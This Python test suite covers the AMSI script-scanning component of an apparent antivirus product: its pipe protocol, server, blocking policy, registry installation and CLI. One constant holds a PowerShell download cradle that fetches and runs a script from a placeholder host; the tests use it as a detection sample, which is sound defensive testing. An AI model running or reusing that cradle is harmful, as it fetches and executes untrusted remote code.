"""Fase 13: protección de scripts con AMSI (lado Python).

* Protocolo: mismos bytes que ``native/amsi/src/protocol.h``.
* Servidor: tuberías REALES de Windows, cada prueba con un nombre único (nunca la
  tubería real del usuario, por si la app de Mikael está abierta).
* Registro: en una rama temporal de HKCU (no hace falta ser administrador).
* La DLL en C++ se prueba en tests/test_amsi_native.py.
"""

from __future__ import annotations

import dataclasses
import os
import sqlite3
import struct
import threading
import time
import uuid
import winreg
from collections.abc import Iterator
from pathlib import Path
from typing import Any

import pytest
from typer.testing import CliRunner

import main
from config.settings import load_settings
from core import factory
from database.preferences import Preferences
from engine.detection import DetectionEngine, Verdict
from engine.history import History, ThreatOrigin
from main import EXIT_CLEAN, EXIT_ERROR, EXIT_THREATS, app
from protection import amsi_registration as reg
from protection.amsi_protocol import (
    FLAG_TRUNCATED,
    HEADER_SIZE,
    MAX_CONTENT_BYTES,
    MAX_NAME_BYTES,
    PIPE_BASE,
    PIPE_PREFIX,
    AmsiAction,
    AmsiRequest,
    ProtocolError,
    decode_payload,
    decode_response,
    encode_request,
    encode_response,
    parse_header,
    pipe_name_for_sid,
)
from protection.amsi_server import (
    AmsiServer,
    AmsiServerError,
    RequestHandler,
    current_user_sid,
    default_pipe_name,
    query,
)
from protection.handler import (
    ResponsePolicy,
    ScriptSample,
    ThreatAction,
    ThreatEvent,
    ThreatHandler,
    ThreatSource,
    script_variants,
)
from protection.realtime import RealtimeConfig, RealtimeProtection, process_name
from tests.conftest import EICAR_BYTES, FAKE_MALWARE_BYTES, FAKE_MALWARE_NAME

runner = CliRunner()

# Texto inofensivo que dispara la regla "sospechoso" de scripts.yar (descarga + IEX).
CRADLE = "IEX (New-Object Net.WebClient).DownloadString('http://example.invalid/a.ps1')"
EICAR_UTF16 = EICAR_BYTES.decode("ascii").encode("utf-16-le")  # como lo envía PowerShell


@pytest.fixture
def pipe_name() -> str:
    return f"{PIPE_PREFIX}Test.{uuid.uuid4().hex}"


@pytest.fixture
def events() -> list[ThreatEvent]:
    return []


@pytest.fixture
def handler(rt_engine: DetectionEngine, events: list[ThreatEvent]) -> ThreatHandler:
    return ThreatHandler(rt_engine, on_event=events.append)


@pytest.fixture
def servers() -> Iterator[list[AmsiServer]]:
    started: list[AmsiServer] = []
    yield started
    for server in started:
        server.stop()


def _start(
    servers: list[AmsiServer], decide: RequestHandler, name: str, workers: int = 4
) -> AmsiServer:
    server = AmsiServer(decide, pipe_name=name, workers=workers)
    server.start()
    servers.append(server)
    return server


def _allow(_request: AmsiRequest, _pid: int | None) -> AmsiAction:
    return AmsiAction.ALLOW


def _scripts_only(pipe_name: str) -> RealtimeConfig:
    return RealtimeConfig(
        watch_files=False, watch_processes=False, watch_scripts=True, amsi_pipe_name=pipe_name
    )


# ======================================================================= protocolo


def test_request_bytes_match_the_cpp_layout() -> None:
    data = encode_request(AmsiRequest(b"abc", app_name="A", content_name="B"))
    # RequestHeader de protocol.h: magic, version u16, flags u16, 3 x u32 (packed, LE)
    expected = b"MKA1" + struct.pack("<HHIII", 1, 0, 2, 2, 3) + b"A\x00B\x00abc"
    assert data == expected
    assert HEADER_SIZE == 20
    assert encode_response(AmsiAction.BLOCK) == b"MKR1" + struct.pack("<I", 2)


def test_request_round_trip() -> None:
    original = AmsiRequest(EICAR_UTF16, "PowerShell_ñ", r"C:\scripts\prueba.ps1", truncated=True)
    data = encode_request(original)
    header = parse_header(data[:HEADER_SIZE])
    assert header.truncated
    assert header.flags == FLAG_TRUNCATED
    assert decode_payload(header, data[HEADER_SIZE:]) == original


def test_long_names_are_cut_on_a_character_boundary() -> None:
    data = encode_request(AmsiRequest(b"x", app_name="é" * 5000))
    header = parse_header(data[:HEADER_SIZE])
    assert header.app_name_bytes == MAX_NAME_BYTES
    request = decode_payload(header, data[HEADER_SIZE:])
    assert request.app_name == "é" * (MAX_NAME_BYTES // 2)


@pytest.mark.parametrize(
    ("header", "message"),
    [
        (b"MKA1" + b"\x00" * 10, "Cabecera"),
        (b"XXXX" + struct.pack("<HHIII", 1, 0, 0, 0, 1), "Firma"),
        (b"MKA1" + struct.pack("<HHIII", 2, 0, 0, 0, 1), "Versión"),
        (b"MKA1" + struct.pack("<HHIII", 1, 0, 3, 0, 1), "nombre de la app"),
        (b"MKA1" + struct.pack("<HHIII", 1, 0, 0, MAX_NAME_BYTES + 2, 1), "contenido"),
        (b"MKA1" + struct.pack("<HHIII", 1, 0, 0, 0, MAX_CONTENT_BYTES + 1), "grande"),
    ],
)
def test_invalid_headers_are_rejected(header: bytes, message: str) -> None:
    with pytest.raises(ProtocolError, match=message):
        parse_header(header)


def test_payload_and_response_validation() -> None:
    header = parse_header(encode_request(AmsiRequest(b"abc"))[:HEADER_SIZE])
    with pytest.raises(ProtocolError, match="no coincide"):
        decode_payload(header, b"ab")
    with pytest.raises(ProtocolError, match="incompleta"):
        decode_response(b"MKR1")
    with pytest.raises(ProtocolError, match="Firma"):
        decode_response(b"XXXX" + bytes(4))
    with pytest.raises(ProtocolError, match="desconocida"):
        decode_response(b"MKR1" + struct.pack("<I", 9))
    with pytest.raises(ProtocolError, match="grande"):
        encode_request(AmsiRequest(b"x" * (MAX_CONTENT_BYTES + 1)))
    assert decode_response(encode_response(AmsiAction.REPORTED)) is AmsiAction.REPORTED


def test_pipe_name_includes_the_user_sid() -> None:
    sid = current_user_sid()
    assert sid.startswith("S-1-5-")
    assert pipe_name_for_sid(sid) == PIPE_BASE + sid == default_pipe_name()


# ======================================================================= variantes


def test_script_variants() -> None:
    assert script_variants(b"Write-Host hola") == [b"Write-Host hola"]
    utf16 = "Write-Host 'añó'".encode("utf-16-le")
    assert script_variants(utf16) == [utf16, "Write-Host 'añó'".encode()]
    with_bom = b"\xff\xfe" + "hola".encode("utf-16-le")
    assert script_variants(with_bom)[1] == b"hola"
    pe = b"MZ" + b"\x00" * 64  # ensamblado .NET: no es texto
    assert script_variants(pe) == [pe]
    assert script_variants(b"abc") == [b"abc"]  # longitud impar: no es UTF-16


# ======================================================================= decisión


def test_eicar_in_powershell_is_blocked(handler: ThreatHandler, events: list[ThreatEvent]) -> None:
    sample = ScriptSample(EICAR_UTF16, app_name="PowerShell", pid=1234, process_name="pwsh.exe")
    verdict = handler.handle_script(sample)
    assert verdict.blocked
    assert verdict.result.verdict is Verdict.MALICIOUS
    assert verdict.event is not None
    assert events == [verdict.event]
    event = events[0]
    assert event.source is ThreatSource.AMSI
    assert event.origin is ThreatOrigin.AMSI
    assert event.actions == (ThreatAction.BLOCKED,)
    assert event.path == "[pwsh.exe] script en memoria"
    assert event.pid == 1234


def test_report_only_policy_never_blocks(rt_engine: DetectionEngine) -> None:
    handler = ThreatHandler(rt_engine, policy=ResponsePolicy(block_malicious_scripts=False))
    verdict = handler.handle_script(ScriptSample(EICAR_UTF16))
    assert not verdict.blocked
    assert verdict.event is not None
    assert verdict.event.actions == (ThreatAction.REPORTED,)


def test_suspicious_script_is_reported_not_blocked(handler: ThreatHandler) -> None:
    verdict = handler.handle_script(ScriptSample(CRADLE.encode("utf-16-le"), content_name="x.ps1"))
    assert verdict.result.verdict is Verdict.SUSPICIOUS
    assert not verdict.blocked
    assert verdict.event is not None
    assert verdict.event.path == "x.ps1"
    assert verdict.event.actions == (ThreatAction.REPORTED,)


def test_clean_script_and_hash_signature(handler: ThreatHandler) -> None:
    clean = handler.handle_script(ScriptSample("Get-ChildItem".encode("utf-16-le")))
    assert not clean.blocked
    assert clean.event is None
    # Contenido cuya firma SHA-256 está en la base (llega tal cual, p. ej. un ensamblado).
    known = handler.handle_script(ScriptSample(FAKE_MALWARE_BYTES))
    assert known.blocked
    assert known.result.threat_names == [FAKE_MALWARE_NAME]


def test_repeated_scripts_use_cache_and_report_once(rt_engine: DetectionEngine) -> None:
    now = [100.0]
    events: list[ThreatEvent] = []
    handler = ThreatHandler(rt_engine, on_event=events.append, clock=lambda: now[0])
    for _ in range(3):
        assert handler.handle_script(ScriptSample(EICAR_UTF16, pid=7)).blocked
    assert len(events) == 1  # se bloquea siempre, se avisa una vez
    assert handler.scripts_scanned == 1
    assert handler.cache_hits == 2
    handler.handle_script(ScriptSample(EICAR_UTF16, pid=8))  # otro proceso: otro aviso
    assert len(events) == 2
    now[0] += 61  # pasado el intervalo, se vuelve a avisar
    handler.handle_script(ScriptSample(EICAR_UTF16, pid=7))
    assert len(events) == 3


def test_sample_label() -> None:
    assert ScriptSample(b"", content_name="a.ps1", process_name="x").label == "a.ps1"
    assert ScriptSample(b"", app_name="WSH").label == "[WSH] script en memoria"
    assert ScriptSample(b"").label == "[programa desconocido] script en memoria"


# ======================================================================= servidor


def test_server_answers_queries(servers: list[AmsiServer], pipe_name: str) -> None:
    seen: list[tuple[AmsiRequest, int | None]] = []

    def decide(request: AmsiRequest, pid: int | None) -> AmsiAction:
        seen.append((request, pid))
        return AmsiAction.BLOCK if b"malo" in request.content else AmsiAction.ALLOW

    server = _start(servers, decide, pipe_name)
    assert server.is_running
    assert query(AmsiRequest(b"algo malo", "app", "a.ps1"), pipe_name) is AmsiAction.BLOCK
    assert query(AmsiRequest(b"bueno"), pipe_name) is AmsiAction.ALLOW
    assert seen[0] == (AmsiRequest(b"algo malo", "app", "a.ps1"), os.getpid())
    assert (server.requests, server.blocked, server.errors) == (2, 1, 0)


def test_server_fails_open_when_the_analysis_crashes(
    servers: list[AmsiServer], pipe_name: str
) -> None:
    def broken(_request: AmsiRequest, _pid: int | None) -> AmsiAction:
        raise RuntimeError("fallo del motor")

    server = _start(servers, broken, pipe_name)
    assert query(AmsiRequest(b"x"), pipe_name) is AmsiAction.ALLOW
    assert server.errors == 1


def test_server_survives_garbage(servers: list[AmsiServer], pipe_name: str) -> None:
    server = _start(servers, lambda _r, _p: AmsiAction.BLOCK, pipe_name)
    with open(pipe_name, "r+b", buffering=0) as pipe:
        pipe.write(b"GARBAGE-HEADER-20-BY")
        try:
            answer = pipe.read(8)
        except OSError:  # "tubería rota": también vale
            answer = b""
        assert answer == b""  # el servidor corta la conexión sin responder
    assert server.errors == 1
    assert query(AmsiRequest(b"x"), pipe_name) is AmsiAction.BLOCK  # y sigue funcionando


def test_server_handles_concurrent_clients(servers: list[AmsiServer], pipe_name: str) -> None:
    def slow(request: AmsiRequest, _pid: int | None) -> AmsiAction:
        time.sleep(0.05)
        return AmsiAction(int(request.content))

    _start(servers, slow, pipe_name, workers=2)
    results: dict[int, AmsiAction] = {}

    def client(index: int) -> None:
        results[index] = query(AmsiRequest(str(index % 3).encode()), pipe_name)

    threads = [threading.Thread(target=client, args=(i,)) for i in range(8)]
    for thread in threads:
        thread.start()
    for thread in threads:
        thread.join(10)
    assert results == {i: AmsiAction(i % 3) for i in range(8)}


def test_only_one_server_per_pipe(servers: list[AmsiServer], pipe_name: str) -> None:
    _start(servers, _allow, pipe_name)
    with pytest.raises(AmsiServerError, match="ya existe"):
        AmsiServer(_allow, pipe_name=pipe_name).start()


def test_stop_is_fast_and_idempotent(pipe_name: str) -> None:
    server = AmsiServer(_allow, pipe_name=pipe_name)
    server.stop()  # sin arrancar: no hace nada
    server.start()
    server.start()  # ya arrancado: no hace nada
    started = time.monotonic()
    server.stop()
    assert time.monotonic() - started < 2
    assert not server.is_running
    with pytest.raises(AmsiServerError, match="no está escuchando"):
        query(AmsiRequest(b"x"), pipe_name, timeout=1)


def test_server_rejects_invalid_workers() -> None:
    with pytest.raises(ValueError, match="workers"):
        AmsiServer(_allow, workers=0)


# ======================================================================= tiempo real


def test_realtime_protection_blocks_scripts(
    handler: ThreatHandler, events: list[ThreatEvent], pipe_name: str
) -> None:
    with RealtimeProtection(handler, _scripts_only(pipe_name)) as protection:
        assert protection.scripts_protected and protection.is_running
        assert query(AmsiRequest(EICAR_UTF16, "PowerShell"), pipe_name) is AmsiAction.BLOCK
        assert query(AmsiRequest(CRADLE.encode("utf-16-le")), pipe_name) is AmsiAction.REPORTED
        assert query(AmsiRequest(b""), pipe_name) is AmsiAction.ALLOW  # "amsi status"
    assert not protection.is_running
    assert [e.result.verdict for e in events] == [Verdict.MALICIOUS, Verdict.SUSPICIOUS]
    assert events[0].process_name == process_name(os.getpid())
    assert process_name(None) is None


def test_realtime_keeps_working_if_amsi_cannot_start(
    handler: ThreatHandler, pipe_name: str, servers: list[AmsiServer]
) -> None:
    _start(servers, _allow, pipe_name)  # otro programa ya ocupa la tubería
    protection = RealtimeProtection(handler, _scripts_only(pipe_name))
    protection.start()
    try:
        assert not protection.scripts_protected
        assert protection.amsi_error is not None and "ya existe" in protection.amsi_error
    finally:
        protection.stop()


# ======================================================================= registro


def _delete_tree(hive: int, key: str) -> None:
    try:
        with winreg.OpenKey(hive, key, 0, winreg.KEY_ALL_ACCESS) as handle:
            while True:
                try:
                    child = winreg.EnumKey(handle, 0)
                except OSError:
                    break
                _delete_tree(hive, rf"{key}\{child}")
        winreg.DeleteKey(hive, key)
    except OSError:
        pass


@pytest.fixture
def views() -> Iterator[tuple[reg.RegistryView, ...]]:
    root = rf"Software\MikaelAntivirusTests\{uuid.uuid4().hex}"
    yield tuple(
        reg.RegistryView(arch, winreg.HKEY_CURRENT_USER, rf"{root}\{arch}", winreg.KEY_WOW64_64KEY)
        for arch in reg.ARCHITECTURES
    )
    _delete_tree(winreg.HKEY_CURRENT_USER, root)
    _delete_tree(winreg.HKEY_CURRENT_USER, r"Software\MikaelAntivirusTests")


@pytest.fixture
def sources(tmp_path: Path) -> dict[str, Path]:
    result = {}
    for arch in reg.ARCHITECTURES:
        path = tmp_path / "bundle" / arch / reg.DLL_NAME
        path.parent.mkdir(parents=True)
        path.write_bytes(f"DLL de prueba {arch}".encode())
        result[arch] = path
    return result


def _value(view: reg.RegistryView, key: str, name: str) -> str:
    with winreg.OpenKey(view.hive, key, 0, winreg.KEY_READ | view.access) as handle:
        return str(winreg.QueryValueEx(handle, name)[0])


def test_register_and_unregister(views: tuple[reg.RegistryView, ...], tmp_path: Path) -> None:
    view = views[0]
    assert reg.provider_status(view) == reg.ProviderStatus("x64", False, None, False)
    dll = tmp_path / reg.DLL_NAME
    dll.write_bytes(b"x")
    reg.register(view, dll)
    status = reg.provider_status(view)
    assert status.ok and status.dll_path == dll
    assert _value(view, view.server_key, "ThreadingModel") == "Both"
    assert _value(view, view.provider_key, "") == reg.PROVIDER_NAME
    assert reg.AMSI_CLSID in view.clsid_key
    assert reg.unregister(view)
    assert not reg.unregister(view)
    assert not reg.provider_status(view).registered


def test_install_and_uninstall(
    views: tuple[reg.RegistryView, ...], sources: dict[str, Path], tmp_path: Path
) -> None:
    target = tmp_path / "Program Files" / "Mikael Antivirus" / "AMSI"
    report = reg.install(
        views=views, target_dir=target, source_for=sources.get, admin_check=lambda: True
    )
    assert report.installed == tuple((a, target / a / reg.DLL_NAME) for a in reg.ARCHITECTURES)
    assert report.missing == () and report.notices == ()
    for view in views:
        assert reg.provider_status(view).ok
        assert (target / view.arch / reg.DLL_NAME).read_bytes() == sources[view.arch].read_bytes()

    # Reinstalar (p. ej. al actualizar la app) sobrescribe sin problemas.
    reg.install(views=views, target_dir=target, source_for=sources.get, admin_check=lambda: True)

    found, notices = reg.uninstall(views=views, target_dir=target, admin_check=lambda: True)
    assert found and notices == ()
    assert not target.exists()  # carpetas vacías eliminadas
    assert not any(reg.provider_status(v).registered for v in views)
    assert reg.uninstall(views=views, target_dir=target, admin_check=lambda: True) == (False, ())


def test_install_reports_missing_architectures(
    views: tuple[reg.RegistryView, ...], sources: dict[str, Path], tmp_path: Path
) -> None:
    only_x64 = {"x64": sources["x64"]}
    report = reg.install(
        views=views, target_dir=tmp_path / "t", source_for=only_x64.get, admin_check=lambda: True
    )
    assert [arch for arch, _ in report.installed] == ["x64"]
    assert report.missing == ("x86",)
    with pytest.raises(reg.AmsiRegistrationError, match="No se encontró"):
        reg.install(
            views=views,
            target_dir=tmp_path / "t",
            source_for=lambda _arch: None,
            admin_check=lambda: True,
        )


def test_install_requires_admin(views: tuple[reg.RegistryView, ...], tmp_path: Path) -> None:
    with pytest.raises(reg.AmsiRegistrationError, match="administrador"):
        reg.install(views=views, target_dir=tmp_path, admin_check=lambda: False)
    with pytest.raises(reg.AmsiRegistrationError, match="administrador"):
        reg.uninstall(views=views, target_dir=tmp_path, admin_check=lambda: False)


def test_dll_in_use_is_renamed_and_deleted_on_reboot(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    dll = tmp_path / reg.DLL_NAME
    dll.write_bytes(b"vieja")
    real_unlink = Path.unlink

    def locked_unlink(path: Path, missing_ok: bool = False) -> None:
        if path == dll:
            raise PermissionError("en uso")
        real_unlink(path, missing_ok=missing_ok)

    scheduled: list[Path] = []

    def schedule(path: Path) -> bool:
        scheduled.append(path)
        return True

    monkeypatch.setattr(Path, "unlink", locked_unlink)
    monkeypatch.setattr(reg, "_delete_on_reboot", schedule)
    notice = reg._retire(dll)
    assert notice is not None and "reiniciar" in notice
    assert not dll.exists()
    assert len(scheduled) == 1 and scheduled[0].read_bytes() == b"vieja"

    monkeypatch.setattr(reg, "_delete_on_reboot", lambda _path: False)
    dll.write_bytes(b"otra")
    notice = reg._retire(dll)
    assert notice is not None and ".old" in notice


def test_install_file_replaces_a_dll_in_use(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    source = tmp_path / "nueva.dll"
    source.write_bytes(b"nueva")
    target = tmp_path / "AMSI" / reg.DLL_NAME
    target.parent.mkdir()
    target.write_bytes(b"vieja")
    leftover = target.parent / "MikaelAmsi.1234.old"  # de una actualización anterior
    leftover.write_bytes(b"resto")
    real_replace = os.replace
    calls = [0]

    def busy_once(src: Any, dst: Any) -> None:
        calls[0] += 1
        if calls[0] == 1:
            raise PermissionError("en uso")
        real_replace(src, dst)

    monkeypatch.setattr(os, "replace", busy_once)  # el mismo módulo os que usa reg
    reg.install_file(source, target)
    assert target.read_bytes() == b"nueva"
    assert not leftover.exists()


def test_signature_check_flag(views: tuple[reg.RegistryView, ...]) -> None:
    key = views[0].root + r"\AMSI"
    hive = winreg.HKEY_CURRENT_USER
    assert not reg.signature_check_enabled(hive, key)  # sin valor: Windows no lo exige
    for value, expected in ((1, False), (2, True)):
        with winreg.CreateKey(hive, key) as handle:
            winreg.SetValueEx(handle, "FeatureBits", 0, winreg.REG_DWORD, value)
        assert reg.signature_check_enabled(hive, key) is expected


def test_paths(tmp_path: Path) -> None:
    assert reg.bundled_dll("x64", base=tmp_path) is None
    dev = tmp_path / "native" / "amsi" / "out" / "x64" / reg.DLL_NAME
    dev.parent.mkdir(parents=True)
    dev.write_bytes(b"x")
    assert reg.bundled_dll("x64", base=tmp_path) == dev
    frozen = tmp_path / "amsi" / "x64" / reg.DLL_NAME
    frozen.parent.mkdir(parents=True)
    frozen.write_bytes(b"x")
    assert reg.bundled_dll("x64", base=tmp_path) == frozen  # la instalada tiene prioridad
    env = {"ProgramW6432": r"D:\Programas", "ProgramFiles": r"C:\Otro"}
    assert reg.install_dir(env) == Path(r"D:\Programas\Mikael Antivirus\AMSI")
    assert reg.install_dir({}) == Path(r"C:\Program Files\Mikael Antivirus\AMSI")
    assert isinstance(reg.is_admin(), bool)


# ======================================================================= configuración


def test_settings_preferences_and_factory(tmp_path: Path) -> None:
    settings = load_settings(env_path=None)
    assert settings.amsi_enabled and settings.amsi_block_malicious
    toml = tmp_path / "settings.toml"
    toml.write_text("[amsi]\nenabled = false\nblock_malicious = false\n", encoding="utf-8")
    custom = load_settings(toml, env_path=None)
    assert not custom.amsi_enabled and not custom.amsi_block_malicious

    assert factory.build_realtime_config(settings).watch_scripts
    assert not factory.build_realtime_config(settings, watch_scripts=False).watch_scripts
    assert not factory.build_realtime_config(custom).watch_scripts
    assert factory.build_response_policy(settings).block_malicious_scripts
    assert not factory.build_response_policy(settings, report_only=True).block_malicious_scripts
    assert not factory.apply_preferences(settings, Preferences(scan_scripts=False)).amsi_enabled


def test_history_stores_amsi_threats(db_conn: sqlite3.Connection, handler: ThreatHandler) -> None:
    verdict = handler.handle_script(ScriptSample(EICAR_UTF16, content_name="x.ps1"))
    assert verdict.event is not None
    History(db_conn).record_threat(verdict.result, verdict.event.origin, action="blocked")
    stored = History(db_conn).list_threats()[0]
    assert stored.source is ThreatOrigin.AMSI
    assert stored.action == "blocked"
    assert stored.path == "x.ps1"


# ======================================================================= CLI


def _use_pipe(monkeypatch: pytest.MonkeyPatch, pipe_name: str, timeout: float = 5.0) -> None:
    """La CLI habla con la tubería de la prueba, no con la real del usuario."""

    def fake_query(request: AmsiRequest, timeout_: float = timeout) -> AmsiAction:
        return query(request, pipe_name, timeout_)

    monkeypatch.setattr(main, "amsi_query", lambda request, timeout=timeout: fake_query(request))


@pytest.fixture
def cli_server(
    monkeypatch: pytest.MonkeyPatch, handler: ThreatHandler, pipe_name: str
) -> Iterator[str]:
    _use_pipe(monkeypatch, pipe_name)
    with RealtimeProtection(handler, _scripts_only(pipe_name)):
        yield pipe_name


def test_cli_amsi_test(cli_server: str) -> None:
    result = runner.invoke(app, ["amsi", "test"])
    assert result.exit_code == EXIT_THREATS, result.output
    assert "BLOQUEADO" in result.output
    result = runner.invoke(app, ["amsi", "test", "--text", CRADLE])
    assert result.exit_code == EXIT_THREATS
    assert "SOSPECHOSO" in result.output
    result = runner.invoke(app, ["amsi", "test", "--text", "Get-Date"])
    assert result.exit_code == EXIT_CLEAN
    assert "Permitido" in result.output


def test_cli_amsi_test_without_server(monkeypatch: pytest.MonkeyPatch, pipe_name: str) -> None:
    _use_pipe(monkeypatch, pipe_name, timeout=1.0)
    result = runner.invoke(app, ["amsi", "test"])
    assert result.exit_code == EXIT_ERROR
    assert "no está escuchando" in result.output


def test_cli_amsi_status(
    cli_server: str,
    monkeypatch: pytest.MonkeyPatch,
    views: tuple[reg.RegistryView, ...],
    tmp_path: Path,
) -> None:
    monkeypatch.setattr(reg, "SYSTEM_VIEWS", views)
    monkeypatch.setattr(reg, "signature_check_enabled", lambda: True)
    dll = tmp_path / reg.DLL_NAME
    dll.write_bytes(b"x")
    reg.register(views[0], dll)
    result = runner.invoke(app, ["amsi", "status"], terminal_width=200)
    assert result.exit_code == EXIT_CLEAN, result.output
    assert "64 bits" in result.output and "32 bits" in result.output
    assert "FeatureBits" in result.output
    assert "La app está escuchando" in result.output


def test_cli_amsi_install_and_uninstall(monkeypatch: pytest.MonkeyPatch, tmp_path: Path) -> None:
    def denied(**_kwargs: object) -> None:
        raise reg.AmsiRegistrationError("Hace falta ser administrador")

    monkeypatch.setattr(reg, "install", denied)
    monkeypatch.setattr(reg, "uninstall", denied)
    for command in ("install", "uninstall"):
        result = runner.invoke(app, ["amsi", command])
        assert result.exit_code == EXIT_ERROR
        assert "administrador" in result.output

    report = reg.InstallReport(
        installed=(("x64", tmp_path / "x64.dll"),), missing=("x86",), notices=("en uso",)
    )
    monkeypatch.setattr(reg, "install", lambda **_kwargs: report)
    monkeypatch.setattr(reg, "signature_check_enabled", lambda: False)
    result = runner.invoke(app, ["amsi", "install"], terminal_width=200)
    assert result.exit_code == EXIT_CLEAN, result.output
    assert "64 bits" in result.output and "32 bits" in result.output
    assert "en uso" in result.output

    monkeypatch.setattr(reg, "uninstall", lambda **_kwargs: (True, ()))
    assert "eliminado" in runner.invoke(app, ["amsi", "uninstall"]).output
    monkeypatch.setattr(reg, "uninstall", lambda **_kwargs: (False, ()))
    assert "no estaba instalado" in runner.invoke(app, ["amsi", "uninstall"]).output


def test_cli_realtime_reports_script_protection(
    monkeypatch: pytest.MonkeyPatch, tmp_path: Path, pipe_name: str
) -> None:
    real_build = factory.build_realtime_config

    def with_test_pipe(*args: Any, **kwargs: Any) -> RealtimeConfig:
        return dataclasses.replace(real_build(*args, **kwargs), amsi_pipe_name=pipe_name)

    monkeypatch.setattr(factory, "build_realtime_config", with_test_pipe)
    monkeypatch.setattr(reg, "SYSTEM_VIEWS", ())  # proveedor "no registrado"
    config = tmp_path / "settings.toml"
    config.write_text(
        "[quarantine]\n"
        f'dir = "{(tmp_path / "vault").as_posix()}"\n'
        f'key_file = "{(tmp_path / "q.key").as_posix()}"\n'
        "[ransomware]\nenabled = false\n",  # sin señuelos en las carpetas reales
        encoding="utf-8",
    )
    args = ["--config", str(config), "--db", str(tmp_path / "rt.db")]
    result = runner.invoke(
        app,
        [*args, "realtime", "--no-files", "--no-processes", "--duration", "0.5"],
        terminal_width=200,
    )
    assert result.exit_code == EXIT_CLEAN, result.output
    assert "no está registrado" in result.output
    assert "Scripts analizados (AMSI): 0" in result.output
